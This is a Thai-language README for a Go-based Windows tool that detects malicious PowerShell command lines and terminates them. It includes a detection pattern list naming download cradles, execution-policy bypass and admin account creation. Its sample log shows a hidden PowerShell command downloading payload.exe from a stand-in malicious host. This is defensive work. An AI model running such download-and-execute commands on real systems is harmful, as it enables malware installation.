# 🛡️ PowerShell RCE Detection System

เครื่องมือตรวจจับและป้องกัน PowerShell Remote Code Execution (RCE) แบบเรียลไทม์ที่พัฒนาด้วย Go สำหรับระบบ Windows

## 📋 คำอธิบาย

PowerShell Detection System เป็นเครื่องมือรักษาความปลอดภัยที่ออกแบบมาเพื่อตรวจจับและหยุดการโจมตีผ่าน PowerShell ที่เป็นอันตราย โดยเฉพาะการโจมตีแบบ Remote Code Execution (RCE) ที่มักใช้ในการติดตั้งมัลแวร์หรือ RAT

### 🎯 วัตถุประสงค์
- ตรวจจับ PowerShell processes ที่มีพฤติกรรมน่าสงสัย
- ป้องกันการโจมตี RCE ผ่าน PowerShell commands
- หยุดการทำงานของมัลแวร์ที่ใช้ PowerShell เป็นตัวกลาง
- เฝ้าระวังการดาวน์โหลดและรันไฟล์ที่เป็นอันตราย

## 🛠️ คุณสมบัติหลัก

### 🔍 **Real-time Process Monitoring**
- สแกนกระบวนการทำงานทุก 1 วินาที
- ตรวจสอบ PowerShell processes ทั้งหมดในระบบ
- วิเคราะห์ command line arguments แบบเรียลไทม์

### 🎯 **Pattern-based Detection**
- ตรวจจับ 37 รูปแบบคำสั่งที่เป็นอันตราย
- ใช้ระบบ scoring ที่ต้องมี pattern ตรงกัน 2 รูปแบบขึ้นไป
- รองรับการตรวจจับคำสั่งที่ซ่อนตัว (Hidden WindowStyle)

### ⚡ **Automatic Threat Response**
- หยุดการทำงานของ process ที่เป็นอันตรายทันที
- แสดงรายละเอียดการโจมตีที่ตรวจพบ
- บันทึกสถิติการตรวจจับและการหยุดการทำงาน

### 🔐 **Administrator Privileges**
- ตรวจสอบสิทธิ์ Administrator อัตโนมัติ
- ใช้ Windows API เพื่อการควบคุม process ที่มีประสิทธิภาพ

## 🚨 รูปแบบการโจมตีที่ตรวจจับได้

### 📥 **Download & Execute Attacks**
- `Invoke-WebRequest` + `-OutFile`
- `DownloadString` / `DownloadFile`
- `WebClient` operations
- Remote file execution

### 🔧 **System Manipulation**
- User account creation (`New-LocalUser`, `net user`)
- Privilege escalation (`Add-LocalGroupMember`)
- Registry modifications
- Service installations

### 🎭 **Stealth Operations**
- Hidden window execution (`-WindowStyle Hidden`)
- Execution policy bypass (`-ExecutionPolicy Bypass`)
- Non-interactive mode (`-NoProfile`, `-NonInteractive`)
- Process injection techniques

### 🌐 **Remote Access Tools**
- RDP connections (`mstsc.exe`)
- Reverse shell commands
- C&C communication patterns
- Payload delivery mechanisms

## 🚀 การใช้งาน

### ความต้องการของระบบ
- **OS**: Windows 10/11 หรือ Windows Server
- **Privileges**: Administrator rights
- **Go Version**: 1.19+ (สำหรับการ compile)

### การติดตั้ง Dependencies
```bash
go mod init powershell-detector
go get golang.org/x/sys/windows
```

### การ Compile
```bash
go build -o powershell-detector.exe main.go
```

### วิธีการรัน
```bash
# รันด้วยสิทธิ์ Administrator
powershell-detector.exe
```

### ตัวอย่างผลลัพธ์
```
[INFO] PowerShell Detector started with enhanced sensitivity
Starting PowerShell RCE Detection System...
Monitoring for malicious PowerShell processes...
Target patterns: 37
  1. powershell.exe
  2. Invoke-WebRequest
  3. -WindowStyle Hidden
  ...
Press Ctrl+C to stop
================================================================================

[THREAT DETECTED] Malicious PowerShell process found!
  PID: 1234
  Process: C:\Windows\System32\WindowsPowerShell\v1.0\powershell.exe
  Command: powershell.exe -WindowStyle Hidden -ExecutionPolicy Bypass -Command "Invoke-WebRequest -Uri 'http://malicious.com/payload.exe' -OutFile '$env:TEMP\malware.exe'"
  Time: 2024-01-15 14:30:25
--------------------------------------------------------------------------------
[KILLED] Process powershell.exe (PID: 1234) terminated successfully

[SUMMARY] PowerShell Detection System stopped
  Threats detected: 1
  Processes killed: 1
```

## 🔬 รายละเอียดทางเทคนิค

### Architecture
```
┌─────────────────────────────────────────────────────────────┐
│                PowerShell Detector                         │
├─────────────────────────────────────────────────────────────┤
│  Process Scanner  │  Pattern Matcher  │  Threat Killer     │
│  ┌─────────────┐   │  ┌─────────────┐   │  ┌─────────────┐   │
│  │ EnumProcess │   │  │ 37 Patterns │   │  │ Terminate   │   │
│  │ GetCmdLine  │   │  │ Score >= 2  │   │  │ Process     │   │
│  │ Filter PS   │   │  │ Case Ignore │   │  │ Log Action  │   │
│  └─────────────┘   │  └─────────────┘   │  └─────────────┘   │
└─────────────────────────────────────────────────────────────┘
```

### Windows API Usage
- **EnumProcesses**: แสดงรายการ process ทั้งหมด
- **GetModuleFileNameExW**: ดึงชื่อไฟล์ executable
- **OpenProcess**: เปิด handle สำหรับ process
- **TerminateProcess**: หยุดการทำงานของ process
- **WMIC**: ดึง command line arguments

### Detection Algorithm
```go
func isMaliciousCommand(cmdLine string) bool {
    matchCount := 0
    for _, pattern := range maliciousPatterns {
        if strings.Contains(cmdLower, strings.ToLower(pattern)) {
            matchCount++
        }
    }
    return matchCount >= 2  // ต้องตรงกัน 2 patterns ขึ้นไป
}
```

## 📊 Malicious Patterns List

### Core PowerShell Commands
```
powershell.exe, Invoke-WebRequest, Invoke-Expression, IEX
DownloadString, DownloadFile, WebClient, Net.WebClient
```

### Stealth & Bypass Techniques
```
-WindowStyle Hidden, -ExecutionPolicy Bypass, -NoProfile
-NonInteractive, cmd.exe /c
```

### File Operations
```
-OutFile, -Uri, $env:TEMP, $outputPath, $url, .exe
```

### User & System Manipulation
```
New-LocalUser, Add-LocalGroupMember, net user, adduser
Set-LocalUser, Administrator, -Password, ConvertTo-SecureString
```

### Remote Access & Control
```
mstsc.exe, loader.exe, taskkill, Start-Process, Start-Sleep
```

## ⚠️ คำเตือนและข้อควรระวัง

- **🔐 Administrator Required**: ต้องรันด้วยสิทธิ์ Administrator เท่านั้น
- **🎯 False Positives**: อาจมีการตรวจจับ PowerShell ที่ถูกต้องผิดพลาด
- **⚡ Real-time Impact**: อาจส่งผลต่อประสิทธิภาพระบบเล็กน้อย
- **🛡️ Security Tool**: ใช้เพื่อการป้องกันเท่านั้น ไม่ใช่เพื่อการโจมตี
- **📝 Logging**: ควรบันทึก log เพื่อการวิเคราะห์เพิ่มเติม

## 🔧 การปรับแต่ง

### เพิ่ม Pattern ใหม่
```go
var maliciousPatterns = []string{
    // เพิ่ม pattern ใหม่ที่นี่
    "your-custom-pattern",
}
```

### ปรับ Sensitivity
```go
return matchCount >= 2  // เปลี่ยนจาก 2 เป็นค่าอื่น
```

### ปรับ Scan Interval
```go
ticker := time.NewTicker(1 * time.Second)  // เปลี่ยนจาก 1 วินาที
```

## 📄 License

เครื่องมือนี้พัฒนาขึ้นเพื่อการป้องกันและรักษาความปลอดภัย กรุณาใช้อย่างรับผิดชอบและถูกกฎหมาย

---

**⚠️ Disclaimer**: เครื่องมือนี้พัฒนาขึ้นเพื่อการป้องกันภัยคุกคามทางไซเบอร์ ผู้พัฒนาไม่รับผิดชอบต่อการใช้งานที่ผิดวัตถุประสงค์หรือก่อให้เกิดความเสียหาย
